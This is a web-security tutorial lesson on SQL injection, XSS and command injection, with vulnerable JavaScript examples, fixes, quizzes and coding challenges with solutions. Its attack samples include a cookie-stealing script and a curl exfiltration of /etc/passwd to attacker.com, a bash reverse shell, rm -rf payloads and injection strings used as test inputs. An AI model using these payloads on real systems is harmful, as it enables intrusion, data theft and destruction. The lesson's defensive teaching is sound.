---
series: web-security
level: 1
title: Injection — SQL, XSS, and Command Injection
lang: javascript
---

# Injection — SQL, XSS, and Command Injection

Injection vulnerabilities occur when untrusted data is sent to an interpreter (a database, a browser, a shell) as part of a command or query. The interpreter cannot tell the difference between data and code, so the attacker's data is executed as code.

Injection has been in the OWASP Top 10 since it was first published. It remains common because the insecure pattern is the intuitive one — building a SQL query by concatenating strings is the first approach any programmer thinks of. By the end of this lesson you will understand SQL injection, XSS, and command injection, and know the defences that eliminate each one.

## SQL Injection

SQL injection occurs when user input is concatenated directly into a SQL query. The attacker inputs SQL syntax that changes the meaning of the query.

```javascript
// VULNERABLE: user input concatenated into SQL
app.get('/users', async (req, res) => {
  const name = req.query.name   // attacker controls this value
  const query = `SELECT * FROM users WHERE name = '${name}'`
  const users = await db.query(query)
  res.json(users)
})
```

**What this shows:**

```text
ATTACK: SQL injection via the search parameter
URL: GET /users?name=' OR '1'='1

QUERY BECOMES:
  SELECT * FROM users WHERE name = '' OR '1'='1'
  
  '1'='1' is always true → returns ALL rows in the users table.
  Attacker gets: every user's email, password hash, personal data.

MORE DESTRUCTIVE ATTACK:
URL: /users?name='; DROP TABLE users; --

QUERY BECOMES:
  SELECT * FROM users WHERE name = ''; DROP TABLE users; --'
  
  Drops the users table. All user data is permanently deleted.
  (The -- is a SQL comment — it comments out the trailing ' from the template.)

EVEN MORE TARGETED:
  UNION SELECT: attacker extracts data from OTHER tables
  Error-based: extracts data through database error messages
  Time-based blind: infers data by measuring response time
```

```javascript
// FIX: parameterised queries (prepared statements)
app.get('/users', async (req, res) => {
  const name = req.query.name   // still untrusted — but now handled safely
  // The ? is a placeholder: the value travels separately from the SQL text
  const users = await db.query(
    'SELECT * FROM users WHERE name = ?',
    [name]   // parameters passed separately — never concatenated
  )
  res.json(users)
})
```

**What this shows:**

```text
WHY PARAMETERISED QUERIES ARE SAFE:
  The query structure is fixed: 'SELECT * FROM users WHERE name = ?'
  The database parses the query structure BEFORE receiving the parameter.
  When the parameter arrives, it is treated as DATA, not as SQL code.
  No amount of SQL syntax in the name parameter can change the query structure.

  An attacker sending: '; DROP TABLE users; --
  Database sees it as: a literal string value to compare with name
  Result: no rows match the literal string '; DROP TABLE users; --'
  
PARAMETERISED QUERY RULES:
  ✓ Always use parameterised queries for ALL user-controlled data
  ✓ Use your database driver's placeholder syntax (?, $1, :name — depends on driver)
  ✓ Even "safe" inputs like integers and booleans should be parameterised
  ✗ NEVER string-concatenate user input into SQL, even with escaping
    (Escaping is insufficient — it can be bypassed with encoding tricks)
```

**CS lens:** The parameterised query pattern is an implementation of the **code/data separation** principle. SQL injection is possible because SQL is a language where data and code share the same string representation. Parameterised queries provide separate channels for code (the query template) and data (the parameters). The database driver ensures that parameters never reach the SQL parser — they are substituted after parsing, so they can only be values, never code. This is the same principle behind template literal tagging (sql\`...\`) in TypeScript ORMs.

## Cross-Site Scripting (XSS)

XSS occurs when untrusted data is included in an HTML page without proper encoding. The browser executes the injected script in the context of the page (with access to cookies, localStorage, and the DOM).

```javascript
// VULNERABLE: user input reflected directly into HTML
app.get('/search', (req, res) => {
  const query = req.query.q
  // If query is: <script>fetch('https://attacker.com/steal?c='+document.cookie)</script>
  res.send(`
    <html>
      <body>
        <h2>Search results for: ${query}</h2>
        <!-- The script tag is rendered and executed by the browser -->
      </body>
    </html>
  `)
})
```

**What this shows:**

```text
XSS ATTACK TYPES:
  
  REFLECTED XSS (non-persistent):
    Attacker crafts a URL with malicious script in a parameter.
    Victim clicks the link. The server reflects the script back in the HTML.
    The browser executes it.
    Attack is in the URL — only affects users who click the malicious link.

  STORED XSS (persistent):
    Attacker posts malicious content (comment, profile name, post body).
    Server stores it in the database.
    When any user views the content: the script executes in their browser.
    Attack persists: every user who views the page is affected.
    Example: a comment containing <script>...</script> that is stored and displayed.

  DOM-BASED XSS:
    Malicious data from the URL is read and written to the DOM by client-side JavaScript.
    No server involvement — the client's own code creates the vulnerability.
    Example: document.write(location.hash) without encoding.

WHAT AN XSS SCRIPT CAN DO:
  → Steal session cookies: document.cookie (and send to attacker server)
  → Log keystrokes: record passwords typed after injection
  → Redirect to phishing sites
  → Perform actions as the victim: post comments, change settings, transfer funds
  → Cryptomine in the victim's browser
```

```javascript
// FIX: encode output for the context it appears in

// HTML encoding: for text content in HTML
function escapeHtml(str) {
  return String(str)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;')
}

app.get('/search', (req, res) => {
  const query = req.query.q
  res.send(`
    <html>
      <body>
        <h2>Search results for: ${escapeHtml(query)}</h2>
        <!-- Now the attacker's <script> becomes &lt;script&gt; — inert text -->
      </body>
    </html>
  `)
})
```

**What this shows:**

```text
XSS DEFENCES:
  
  SERVER-SIDE RENDERING:
    ✓ Encode all user data for the context: HTML (escapeHtml), JS (JSON.stringify),
      URL (encodeURIComponent), CSS (use CSS-specific encoding)
    ✓ Use a templating engine with auto-escaping (Handlebars, Jinja, EJS with <%=)
    ✗ NEVER use innerHTML with unsanitised user data

  CLIENT-SIDE (DOM):
    ✓ Set element.textContent = userInput (the text is never parsed as HTML)
    ✗ NEVER: element.innerHTML = userInput (treats as HTML)
    ✗ NEVER: document.write(userInput)
    ✗ NEVER: eval(userInput)

  CONTENT SECURITY POLICY (HTTP header):
    Content-Security-Policy: default-src 'self'; script-src 'self'
    Blocks inline scripts and scripts from external origins.
    A CSP is a defence-in-depth measure — it does not replace output encoding.

  HttpOnly COOKIES:
    Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict
    HttpOnly: JavaScript cannot read this cookie — XSS cannot steal it.
    This is why auth tokens should be HttpOnly cookies, not localStorage.
```

```check
Why does a parameterised query stop SQL injection?
- [x] The SQL text and the values travel separately; the database never parses a value as SQL, whatever characters it contains :: `' OR '1'='1` is just a strange email address.
- [ ] It escapes quotes in the values :: Escaping is a different, more fragile technique.
- [ ] It runs the query with fewer permissions :: Permissions limit damage; they don't stop injection.
```

```check
Why isn't one `escapeHtml` function enough to stop all XSS?
- [ ] It is enough, if it escapes `<` and `>` :: Not inside an attribute, a URL or a script.
- [x] The right encoding depends on where the value goes: HTML text, an attribute, a URL, inside a `<script>`; `javascript:alert(1)` contains nothing HTML-escaping removes :: Encode for the context, and validate URLs by scheme.
- [ ] XSS is only possible with `innerHTML` :: `href`, `src`, inline handlers and `eval` are all sinks too.
```

## Command Injection

Command injection occurs when user input is passed to a system shell command. The attacker injects shell metacharacters to run arbitrary commands on your server.

```javascript
// VULNERABLE: user input passed to a shell command
const { exec } = require('child_process')

app.post('/convert', (req, res) => {
  const filename = req.body.filename   // attacker-controlled
  // Intended: convert an image file
  exec(`convert ${filename} output.png`, (err, stdout) => {
    if (err) res.status(500).send(err)
    else res.send('Converted')
  })
})
```

**What this shows:**

```text
ATTACK:
  filename = "input.jpg; cat /etc/passwd > /tmp/stolen.txt; curl attacker.com < /tmp/stolen.txt"

  COMMAND BECOMES:
    convert input.jpg; cat /etc/passwd > /tmp/stolen.txt; curl attacker.com < /tmp/stolen.txt
    
  Result: the server's /etc/passwd is sent to the attacker's server.
  From there: escalate to reading environment variables (secrets), SSH keys, etc.

MORE DANGEROUS:
  filename = "$(rm -rf ~)"     → deletes everything the server user can write to
  filename = "x; bash -i >& /dev/tcp/attacker.com/4444 0>&1"  → reverse shell
```

```javascript
// FIX: use execFile() with explicit argument array (no shell)
const { execFile } = require('child_process')

app.post('/convert', (req, res) => {
  const filename = req.body.filename

  // Validate: only allow alphanumeric, -, _, and .
  if (!/^[a-z0-9_\-\.]+$/i.test(filename)) {
    return res.status(400).send('Invalid filename')
  }

  // execFile: does NOT invoke a shell — arguments are passed directly to the program
  // No shell metacharacters are interpreted
  execFile('convert', [filename, 'output.png'], (err) => {
    if (err) res.status(500).send(err)
    else res.send('Converted')
  })
})
```

**SE lens:** The pattern that prevents all three injection vulnerabilities is the same: **parameterisation / separation of code and data**. SQL: use `?` placeholders. HTML: use `textContent` or encoding functions. Shell: use `execFile` with a separate argument array, never `exec` with string concatenation. In each case, the interpreter receives code and data through separate channels, so it cannot confuse them. Wherever data is being interpolated into a command or document, ask: "Is this parameterised or concatenated?" If concatenated: it is vulnerable.

**Common mistakes:**
- "Safe" escaping instead of parameterisation — manually escaping SQL special characters is error-prone and can be bypassed with encoding tricks. Always use prepared statements; never escape and concatenate.
- Only encoding on output but not validating on input — encoding prevents display-level XSS, but stored XSS still enters the database. Validate input format AND encode output.
- Using `innerHTML` for performance with "safe" HTML — wrapping user content in `escapeHtml` then assigning to `innerHTML` is fragile. A future developer adds a path where `innerHTML` is used without escaping. Use `textContent` for user text; use a well-tested library for rendering sanitised HTML.

**Debug tip:** To test for XSS vulnerabilities: input `<script>alert('XSS')</script>` into every text field and URL parameter. If an alert pops up, you have a reflected or stored XSS vulnerability. For SQL injection: try `' OR '1'='1` in text fields that filter database results. A blank filter showing all results, or a database error message in the response, indicates vulnerability. Use automated scanners (OWASP ZAP, Burp Suite) to systematically test all inputs.

## Challenge: injection_defence

Table and column names can't be sent as query parameters, so they must come from an **allowlist**; values always go in as parameters. Write `buildSafeQuery(tableName, filters)` and `safeHtmlText(text)`.

The allowlist, as a constant `SCHEMA`: `users` (`id`, `email`, `status`, `created_at`), `orders` (`id`, `user_id`, `status`, `total`), `products` (`id`, `name`, `category`, `price`).

- Unknown table: `Error('Invalid table name: X')`. Unknown column: `Error('Invalid column: X')`.
- Each filter becomes `column = ?`, joined with ` AND `, values pushed to `params` in order. A `null` value becomes `column IS NULL` (no parameter); an array becomes `column IN (?, ?)` with one parameter per item, and an empty array throws `Error('Empty list for X')`.
- Return `{ sql: 'SELECT * FROM users WHERE ...', params }`; no filters means no `WHERE`.

`safeHtmlText` encodes `&`, `<`, `>`, `"` and `'` as `&amp;`, `&lt;`, `&gt;`, `&quot;` and `&#39;`. Encode `&` first, or you'll double-encode the others.

**▶ Run Tests** calls your code with the inputs in the tests below and with others you can't see.

```hint
Look tables up with `Object.hasOwn(SCHEMA, tableName)`, so `'toString'` isn't a table.
---
Loop over `Object.entries(filters)`, pushing a clause string and its parameters for each; `value.map(() => '?').join(', ')` makes the `IN` list.
---
Chain the replacements in `safeHtmlText`, starting with `.replace(/&/g, '&amp;')`.
```

```challenge javascript
function buildSafeQuery(tableName, filters = {}) {
  // allowlisted names, parameterised values
}

function safeHtmlText(text) {
  // encode & < > " '
}
```

```test
const errorOf = (fn) => { try { fn(); return 'no error' } catch (error) { return error.message } }
assert buildSafeQuery('users', {}).sql === 'SELECT * FROM users' && buildSafeQuery('users', {}).params.length === 0
const q = buildSafeQuery('orders', { status: 'pending', user_id: "42' OR '1'='1" })
assert q.sql === 'SELECT * FROM orders WHERE status = ? AND user_id = ?' && q.params[1] === "42' OR '1'='1" && q.params.length === 2
const list = buildSafeQuery('products', { category: ['tools', 'tech'], price: null })
assert list.sql === 'SELECT * FROM products WHERE category IN (?, ?) AND price IS NULL' && list.params.join() === 'tools,tech'
assert errorOf(() => buildSafeQuery('system_secrets', {})) === 'Invalid table name: system_secrets' && errorOf(() => buildSafeQuery('users', { 'email = email OR 1=1 --': 'x' })) === 'Invalid column: email = email OR 1=1 --' && errorOf(() => buildSafeQuery('toString', {})) === 'Invalid table name: toString'
assert errorOf(() => buildSafeQuery('orders', { status: [] })) === 'Empty list for status'
assert safeHtmlText(`<img src=x onerror="alert('hi')"> & more`) === '&lt;img src=x onerror=&quot;alert(&#39;hi&#39;)&quot;&gt; &amp; more' && safeHtmlText('Hello, world!') === 'Hello, world!' && safeHtmlText('&lt;') === '&amp;lt;'
```

```solution
const SCHEMA = {
  users: ['id', 'email', 'status', 'created_at'],
  orders: ['id', 'user_id', 'status', 'total'],
  products: ['id', 'name', 'category', 'price'],
}

function buildSafeQuery(tableName, filters = {}) {
  if (!Object.hasOwn(SCHEMA, tableName)) throw new Error(`Invalid table name: ${tableName}`)
  const clauses = []
  const params = []

  for (const [column, value] of Object.entries(filters)) {
    if (!SCHEMA[tableName].includes(column)) throw new Error(`Invalid column: ${column}`)
    if (value === null) {
      clauses.push(`${column} IS NULL`)
    } else if (Array.isArray(value)) {
      if (value.length === 0) throw new Error(`Empty list for ${column}`)
      clauses.push(`${column} IN (${value.map(() => '?').join(', ')})`)
      params.push(...value)
    } else {
      clauses.push(`${column} = ?`)
      params.push(value)
    }
  }

  const where = clauses.length > 0 ? ` WHERE ${clauses.join(' AND ')}` : ''
  return { sql: `SELECT * FROM ${tableName}${where}`, params }
}

function safeHtmlText(text) {
  return String(text)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;')
}
```

## Challenge: safe_link

A user's profile has a "website" field shown as `<a href="...">`. HTML-escaping it doesn't help: `javascript:alert(document.cookie)` has nothing to escape and runs when clicked. Write `safeLink(url)`: return the trimmed URL if it's safe, else `'about:blank'`.

- Safe: `http:`, `https:` and `mailto:` URLs, and relative URLs like `/profile/7` or `page.html#top`.
- Everything else is unsafe: `javascript:`, `data:`, `vbscript:`, anything that isn't a string.
- Attackers dodge naive checks: `' JaVaScRiPt:alert(1)'`, or a tab or newline in the middle of the scheme (`'java\tscript:'`), which browsers silently remove. Don't fight them with patterns: parse the URL the way the browser does, with `new URL(url, base)`, and check its `protocol` against an **allowlist**.

**▶ Run Tests** calls your code with the inputs in the tests below and with others you can't see.

```hint
`new URL(trimmed, 'https://placeholder.invalid')` resolves relative URLs against the dummy base, so they come out as `https:`.
---
The URL parser lower-cases the scheme and strips tabs and newlines, exactly like the browser. Check `['http:', 'https:', 'mailto:'].includes(parsed.protocol)`.
---
Wrap the parse in `try`/`catch`: a string the parser rejects is unsafe.
```

```challenge javascript
function safeLink(url) {
  // the trimmed URL if its scheme is allowed, else 'about:blank'
}
```

```test
assert safeLink('https://example.com/a?b=1') === 'https://example.com/a?b=1' && safeLink('/profile/7') === '/profile/7' && safeLink('mailto:ada@example.com') === 'mailto:ada@example.com'
assert safeLink('javascript:alert(1)') === 'about:blank' && safeLink(' JaVaScRiPt:alert(1)') === 'about:blank'
assert safeLink('java\tscript:alert(1)') === 'about:blank' && safeLink('java\nscript:alert(1)') === 'about:blank'
assert safeLink('data:text/html,<script>alert(1)</script>') === 'about:blank' && safeLink('vbscript:msgbox(1)') === 'about:blank' && safeLink(42) === 'about:blank'
assert safeLink('  https://example.com  ') === 'https://example.com' && safeLink('page.html#top') === 'page.html#top'
```

```solution
const SAFE_PROTOCOLS = ['http:', 'https:', 'mailto:']

function safeLink(url) {
  if (typeof url !== 'string') return 'about:blank'
  const trimmed = url.trim()
  try {
    const parsed = new URL(trimmed, 'https://placeholder.invalid')
    return SAFE_PROTOCOLS.includes(parsed.protocol) ? trimmed : 'about:blank'
  } catch {
    return 'about:blank'
  }
}
```

## Challenge: safe_command_args

An image service resizes uploads with an external program. Building a shell string like `convert ${filename} -resize ${width}x out/${filename}` hands the shell `photo.jpg; rm -rf /`. The fix is to pass an **array** of arguments to `execFile` (no shell at all) and to validate each one.

Write `buildConvertArgs(filename, width)`, returning `[filename, '-resize', '<width>x', 'out/<filename>']`:

- `filename`: letters, digits, `_`, `.` and `-` only, not starting with `-` or `.`, and no `..`. Else `Error('Invalid filename')`. A name starting with `-` is **option injection**: even without a shell, `-rf` or `--output=/etc/passwd` would be read as a flag.
- `width`: an integer from 1 to 4000 (a number, not the string `'300'`). Else `Error('Invalid width')`.

**▶ Run Tests** calls your code with the inputs in the tests below and with others you can't see.

```hint
One pattern does most of the filename work: `/^[A-Za-z0-9_][A-Za-z0-9_.-]*$/`. Its first character class leaves out `-` and `.`.
---
Add a separate check for `..`; the pattern alone allows `a..b`.
---
`Number.isInteger(width)` is false for `'300'`, `2.5` and `NaN`.
```

```challenge javascript
function buildConvertArgs(filename, width) {
  // validated argument array for execFile
}
```

```test
const errorOf = (fn) => { try { fn(); return 'no error' } catch (error) { return error.message } }
const args = buildConvertArgs('holiday_2024.jpg', 800)
assert Array.isArray(args) && args.join(' ') === 'holiday_2024.jpg -resize 800x out/holiday_2024.jpg'
assert errorOf(() => buildConvertArgs('photo.jpg; rm -rf /', 800)) === 'Invalid filename' && errorOf(() => buildConvertArgs('photo$(whoami).jpg', 800)) === 'Invalid filename'
assert errorOf(() => buildConvertArgs('-rf', 800)) === 'Invalid filename' && errorOf(() => buildConvertArgs('--output=x', 800)) === 'Invalid filename'
assert errorOf(() => buildConvertArgs('../secret.jpg', 800)) === 'Invalid filename' && errorOf(() => buildConvertArgs('a..b.jpg', 800)) === 'Invalid filename' && errorOf(() => buildConvertArgs('.env', 800)) === 'Invalid filename'
assert errorOf(() => buildConvertArgs('a.jpg', '300')) === 'Invalid width' && errorOf(() => buildConvertArgs('a.jpg', 0)) === 'Invalid width' && errorOf(() => buildConvertArgs('a.jpg', 4001)) === 'Invalid width' && errorOf(() => buildConvertArgs('a.jpg', 2.5)) === 'Invalid width'
assert buildConvertArgs('a.jpg', 4000)[2] === '4000x' && errorOf(() => buildConvertArgs(['a.jpg'], 10)) === 'Invalid filename'
```

```solution
const SAFE_FILENAME = /^[A-Za-z0-9_][A-Za-z0-9_.-]*$/

function buildConvertArgs(filename, width) {
  if (typeof filename !== 'string' || !SAFE_FILENAME.test(filename) || filename.includes('..')) {
    throw new Error('Invalid filename')
  }
  if (!Number.isInteger(width) || width < 1 || width > 4000) throw new Error('Invalid width')
  return [filename, '-resize', `${width}x`, `out/${filename}`]
}
```
